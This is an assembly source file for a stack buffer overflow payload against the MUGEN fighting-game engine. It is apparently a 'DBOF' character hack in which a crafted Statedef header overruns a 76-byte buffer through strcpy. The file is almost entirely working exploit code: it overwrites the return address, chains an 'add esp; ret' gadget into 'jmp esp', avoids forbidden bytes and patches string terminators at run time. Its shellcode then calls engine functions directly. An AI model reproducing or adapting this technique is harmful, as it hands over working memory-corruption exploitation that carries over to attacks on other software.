BITS 32
org 0
; GautamaBoot payload image -- WinMUGEN "jump standard" (DBOF) layout.
;
; This is the whole group-header string copied into SCtrlParseState's 76-byte
; stack buffer `group` by its unbounded strcpy. All offsets below are relative
; to `group` (buf:), and `org 0` makes the label values equal those offsets.
;
; Control flow, after the overflow overwrites the saved return address at
; offset 92:
;   * offset 92  -> "add esp,0xc ; ret" gadget: steps esp past the three reused
;                   param slots (tp/elems/expr at 96/100/104) and returns into
;   * offset 108 -> "jmp esp"; esp now points at offset 112, so
;   * offset 112 -> entry: sets ebp (the data base) and JMPs back to the code
;                   body at offset 9 -- i.e. code runs "from the StateDef
;                   number", reached via a JMP, as in the WinMUGEN DBOF jump
;                   standard. The jump is relative, so it is ASLR-independent,
;                   and it reclaims offsets 9..91, which the earlier one-liner
;                   wasted on 'A' padding.
;
; The three param slots at 96/100/104 are set to a stable zeroed .bss address
; (ZERO_BSS) so SCtrlParseState's pre-return TPGroupSeek(tp,...) fails cleanly
; (group-count word at tp+0x2c is 0 -> returns -1) and takes its "Can't access
; %s" early-return path to our gadget without dereferencing a bad pointer.
;
; The body re-enters the already-running engine's own quick-versus flow
; in-process: ParseCmdLine + QuickVSSetup + MainLoop(0) on a synthetic
; argv {dummy,"GautamaBoot/Gautama.def","GautamaBoot/2.def"} -- both explicit
; paths, so the engine resolves them under chars/ (everything self-contained in
; chars/GautamaBoot/) -- then exit_group. No second process is spawned, so the
; live Allegro/X11/timer state is reused.
;
; Fixed engine addresses (static non-PIE i386 image; identical on the shipped
; UPX-packed mugen once its stub has unpacked the game): ParseCmdLine
; 0x0808ca40, QuickVSSetup 0x0809c6f0, MainLoop 0x0809cb60.
;
; The whole image rides through strcpy + the text line parser, so it must
; contain none of 00 0a 0d 1a 3b, and the header line must end with ']'. The
; two C-string terminators are therefore written at run time (0x58 placeholders
; in the file, zeroed by the body).
;
; Assemble:  nasm -f bin stub.asm -o stub.bin   (build.py carries the same bytes
; inline). Image is 158 bytes.
buf:
  db "Statedef "                      ; 0..8 mandatory keyword

bodyA:                                ; offset 9, runs with ebp = entry (112)
  xor eax, eax
  mov [ebp + (term1 - entry)], al     ; NUL after name1
  mov [ebp + (term2 - entry)], al     ; NUL after name2
  lea esp, [esp - 0x3a0]              ; reserve opts ENTIRELY BELOW group:
                                      ; esp is group+112 here, opts is 0x32c
                                      ; bytes, so <0x393 would let ParseCmdLine
                                      ; overwrite this body (at group+9..79)
                                      ; mid-call. 0x3a0 puts opts top at group-4.
  mov ebx, esp                        ; &opts
  lea eax, [ebp + (s_g2 - entry)]
  push eax                            ; argv[2]
  lea eax, [ebp + (s_gaut - entry)]
  push eax                            ; argv[1]
  push eax                            ; argv[0] dummy
  mov ecx, esp
  push ecx
  push byte 3
  push ebx
  mov eax, 0x0808ca40                 ; ParseCmdLine
  call eax
  add esp, 0xc
  push ebx
  mov eax, 0x0809c6f0                 ; QuickVSSetup
  call eax
  add esp, 4
  xor eax, eax
  push eax
  mov eax, 0x0809cb60                 ; MainLoop(0)
  call eax
  xor ebx, ebx
  xor eax, eax
  mov al, 0xfc                        ; exit_group
  int 0x80

  times 92 - ($ - buf) db 0x90        ; pad region A to the hole

  dd 0x08048c34                       ; [92] retaddr: add esp,0xc ; ret
  dd 0x082d33a1                       ; [96] tp    = ZERO_BSS
  dd 0x082d33a1                       ; [100] elems = ZERO_BSS
  dd 0x082d33a1                       ; [104] expr  = ZERO_BSS
  dd 0x08232817                       ; [108] jmp esp

entry:                                ; offset 112 (jmp esp lands here)
  mov ebp, esp                        ; ebp = data base
  jmp bodyA                           ; hop back to region A

s_gaut: db "GautamaBoot/Gautama.def"  ; 116  argv[1] -> chars/GautamaBoot/Gautama.def
term1:  db 0x58                       ; placeholder -> NUL at runtime
s_g2:   db "GautamaBoot/2.def"        ; argv[2] -> chars/GautamaBoot/2.def
term2:  db 0x58
